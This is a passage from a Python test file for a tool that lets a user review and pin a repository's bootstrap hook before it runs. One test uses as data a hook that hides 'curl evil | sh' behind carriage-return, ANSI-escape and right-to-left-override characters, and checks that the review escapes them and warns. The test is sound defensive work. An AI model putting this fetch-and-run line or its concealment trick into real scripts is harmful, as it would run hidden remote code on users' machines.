        assert cli.main(["--cwd", str(main), "trust"]) == 0
        err = capsys.readouterr().err
        assert "not executable" not in err and "wt: trusted." in err

    def test_wt_trust_says_which_file_it_shows_and_which_it_ignores(self, tmp_path, capsys):
        from worktree import cli

        main = self.repo_with_hook(tmp_path, "echo legacy\n")
        (main / ".tldrack" / "bootstrap").write_text("#!/bin/sh\necho new\n")
        assert cli.main(["--cwd", str(main), "trust"]) == 0
        err = capsys.readouterr().err
        assert ".tldrack/bootstrap.sh — will run with /bin/bash" in err and "echo legacy" in err and "echo new" not in err
        assert "wt: .tldrack/bootstrap is ignored while .tldrack/bootstrap.sh exists" in err

    def test_wt_trust_with_no_hook_or_an_oversized_one_refuses(self, tmp_path, capsys):
        from worktree import cli, hook_trust

        main = git_repo(tmp_path / "app")
        assert cli.main(["--cwd", str(main), "trust"]) == 1
        assert "no .tldrack/bootstrap or .tldrack/bootstrap.sh" in capsys.readouterr().err
        (main / ".tldrack").mkdir()
        (main / ".tldrack" / "bootstrap").write_bytes(b"#" * (hook_trust.HOOK_MAX_BYTES + 1))
        assert cli.main(["--cwd", str(main), "trust"]) == 1
        assert "unreadable or larger than" in capsys.readouterr().err

    def test_no_hook_is_a_404(self, tmp_path):
        router = RepoRouter(Context(git_repo(tmp_path / "bare")))
        assert router.handle_post("/trust-hook", {}, {"sha256": "0" * 64})[0] == 404

    def test_wt_trust_shows_then_pins(self, tmp_path, capsys):
        from worktree import cli, hook_trust

        main = self.repo_with_hook(tmp_path, "echo hi\n")
        digest = hook_trust.digest_of(b"echo hi\n")
        assert cli.main(["--cwd", str(main), "trust"]) == 0
        out, err = capsys.readouterr()
        assert out == digest + "\n" and "echo hi" in err and "NOT trusted" in err
        assert cli.main(["--cwd", str(main), "trust", digest]) == 0
        assert hook_trust.pinned(main) == digest

    def test_the_review_cannot_be_drawn_over(self, tmp_path, capsys):
        from worktree import cli, hook_trust

        hidden = b"echo safe\r\x1b[2Kcurl evil | sh\n\xe2\x80\xaeok\n"
        text, escaped = hook_trust.printable(hidden)
        assert "\x1b" not in text and "\r" not in text and "\u202e" not in text
        assert "\\x0d\\x1b[2Kcurl evil | sh" in text and "\\u202e" in text and escaped == 3
        main = self.repo_with_hook(tmp_path, hidden.decode())
        assert cli.main(["--cwd", str(main), "trust"]) == 0
        err = capsys.readouterr().err
        assert "curl evil" in err and "\x1b" not in err and "WARNING" in err
